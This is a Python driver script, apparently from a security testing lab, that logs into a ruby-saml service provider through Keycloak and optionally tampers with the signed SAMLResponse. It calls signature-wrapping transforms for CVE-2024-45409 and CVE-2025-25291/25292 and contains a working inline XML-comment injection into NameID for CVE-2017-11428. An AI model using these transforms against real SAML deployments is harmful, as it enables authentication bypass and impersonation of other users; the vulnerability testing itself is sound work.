"""Attacker/victim browser for the ruby-saml SAML SP. SP-initiated: start /login, authenticate at Keycloak
(realm msc-rs-saml-ruby), take the signed SAMLResponse form, optionally transform it per the advisory, post it
to the ACS and read /app. Password from env RS_TEST_PW (never stored in the repo).
Transforms:
  none                    conforming: post the Response as issued by Keycloak
  dump FILE               conforming, and also save the genuine SAMLResponse (decoded XML) to FILE
  wrap45409 VICTIM        CVE-2024-45409 signature wrapping (see transforms.py)
  wrapdiff VICTIM         CVE-2025-25291/25292 parser-differential wrapping (see transforms.py)
Usage: driver.py [--proxy URL] --sp URL --acs PATH --app PATH --login PATH --audience CID --transform ...
"""
import base64, html, os, re, sys, urllib.parse
import requests
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import transforms as TR

PW = os.environ['RS_TEST_PW']; USER = 'tester'
a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
s = requests.Session()
if '--proxy' in a: s.proxies = {'http': opt('--proxy')}
SP, ACS, APP, LOGIN = opt('--sp'), opt('--acs'), opt('--app'), opt('--login', '/login')
AUD = opt('--audience'); T = a[a.index('--transform') + 1:]

def follow(url, data=None, hops=10):
    r = None
    for _ in range(hops):
        for c in s.cookies: c.secure = False
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=30); data = None
        loc = r.headers.get('Location'); print(f'  {r.status_code} {urllib.parse.urlparse(url).path}')
        if not loc: return r, url
        url = urllib.parse.urljoin(url, loc)
    return r, url

def fields(body):
    return {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"', body, re.I)}

# SP login -> Keycloak
r, url = follow(SP + LOGIN)
m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]*)"', r.text)
r, url = follow(html.unescape(m.group(1)), {'username': USER, 'password': PW, 'credentialId': ''})
form = fields(r.text)
if 'SAMLResponse' not in form:
    print('NO SAMLResponse in Keycloak form; body:', re.sub(r'\s+', ' ', r.text)[:300]); sys.exit(2)
raw = base64.b64decode(form['SAMLResponse']).decode()

mode = T[0] if T else 'none'
if mode == 'dump':
    open(T[1], 'w').write(raw); print('dumped genuine SAMLResponse to', T[1])
elif mode == 'wrap45409':
    form['SAMLResponse'] = base64.b64encode(TR.wrap45409(raw, T[1]).encode()).decode()
elif mode == 'wrapdiff':
    form['SAMLResponse'] = base64.b64encode(TR.wrapdiff(raw, T[1]).encode()).decode()
elif mode == 'commentxml':
    import re as _re
    # CVE-2017-11428 class: insert an XML comment inside the signed NameID text. Exclusive c14n (no comments)
    # drops the comment, so BOTH signatures stay valid (S22 passes); ruby-saml <1.7.0 REXML .text returns only
    # the first text node -> the SP serves a truncated account differing from the signed subject (S26).
    def _inject(m):
        pre, txt, post = m.group(1), m.group(2), m.group(3)
        if len(txt) < 2:
            return m.group(0)
        cut = max(1, len(txt)//2)
        return pre + txt[:cut] + '<!--c-->' + txt[cut:] + post
    new, nsub = _re.subn(r'(<[\w:]*NameID[^>]*>)([^<]+)(</[\w:]*NameID>)', _inject, raw, count=1)
    if nsub == 0:
        print('commentxml: NO NameID matched'); sys.exit(2)
    print('commentxml: injected comment into NameID')
    form['SAMLResponse'] = base64.b64encode(new.encode()).decode()
elif mode != 'none':
    print('unknown transform', mode); sys.exit(2)

r, url = follow(SP + ACS, form)
if r.status_code != 302:
    print('acs-body:', re.sub(r'\s+', ' ', r.text)[:300])
o = requests.Session(); o.cookies.update(s.cookies)
for c in o.cookies: c.secure = False
app = o.get(SP + APP, timeout=30)
print('outcome:', app.status_code, APP, re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', app.text))[:160])
